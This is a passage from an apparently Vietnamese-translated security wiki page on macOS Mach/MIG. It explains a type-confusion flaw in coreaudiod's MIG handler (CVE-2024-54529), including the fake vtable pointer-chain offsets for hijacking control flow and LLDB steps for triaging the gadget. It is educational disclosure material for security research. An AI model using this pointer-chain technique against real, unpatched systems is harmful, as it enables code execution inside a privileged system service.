Về cơ bản, MIC **tạo mã cần thiết** để máy chủ và máy khách giao tiếp theo một định nghĩa nhất định (trong IDL — Ngôn ngữ định nghĩa giao diện). Dù mã được tạo ra có xấu đến đâu, nhà phát triển chỉ cần nhập mã đó và phần mã của họ sẽ đơn giản hơn nhiều so với trước.

Để biết thêm thông tin, hãy xem:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Nhầm lẫn kiểu trong trình xử lý MIG → chiếm quyền chuỗi con trỏ vtable giả

Nếu trình xử lý MIG **lấy một đối tượng C++ bằng ID do thông điệp Mach cung cấp** (ví dụ: từ Object Map nội bộ), rồi **giả định đó là một kiểu cụ thể mà không xác thực kiểu động thực tế**, các lời gọi ảo về sau có thể được điều hướng qua các con trỏ do kẻ tấn công kiểm soát. Trong dịch vụ `com.apple.audio.audiohald` của `coreaudiod` (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` dùng `HALS_Object` được tra cứu như một `ioct` và thực thi lời gọi vtable thông qua:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Vì `rax` bắt nguồn từ **nhiều lần giải tham chiếu**, việc khai thác cần một chuỗi con trỏ có cấu trúc thay vì chỉ ghi đè một lần. Một bố cục khả thi:

1. Trong **đối tượng heap bị nhầm kiểu** (được xử lý như `ioct`), đặt một **con trỏ tại +0x68** trỏ đến vùng nhớ do kẻ tấn công kiểm soát.
2. Tại vùng nhớ được kiểm soát đó, đặt một **con trỏ tại +0x0** trỏ đến một **vtable giả**.
3. Trong vtable giả, ghi **địa chỉ đích của lời gọi tại +0x168**, để trình xử lý nhảy đến mã do kẻ tấn công chọn khi giải tham chiếu `[rax+0x168]`.

Conceptually:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Phân tích ban đầu bằng LLDB để xác định gadget

1. **Đặt điểm dừng tại trình xử lý gây lỗi** (hoặc `mach_msg`/`dispatch_mig_server`) rồi kích hoạt sự cố để xác nhận chuỗi điều phối (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Trong khung ngăn xếp khi sự cố xảy ra, tháo lắp mã để ghi lại **độ lệch của vị trí gọi gián tiếp** (`call qword ptr [rax + 0x168]`).
3. Kiểm tra thanh ghi/bộ nhớ để xác minh nguồn gốc của `rdi` (đối tượng cơ sở) và `rax` (con trỏ vtable), cũng như liệu dữ liệu được kiểm soát có thể đạt đến các độ lệch nêu trên hay không.
4. Dùng sơ đồ độ lệch để định hình heap theo chuỗi **0x68 -> 0x0 -> 0x168** và biến lỗi nhầm kiểu thành một vụ chiếm quyền điều khiển luồng thực thi đáng tin cậy bên trong dịch vụ Mach.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Cổng Mach – Tài liệu Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Chèn mã trên macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – chèn dylib bằng dlopen vào một tác vụ Mach từ xa (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Đừng nói cùng lúc: Nâng cao đặc quyền trên macOS bằng cách giả mạo mã thông báo kiểm toán – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (cấu trúc và cờ của thông điệp Mach)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (giao diện MIG thao tác cổng)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, thao tác cổng luồng/tác vụ)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – Sổ tay MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Dự án Zero – Rào chắn âm thanh 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Thông tin về lỗ hổng truy cập bộ nhớ kernel qua processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (các quyền cổng và nội bộ)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
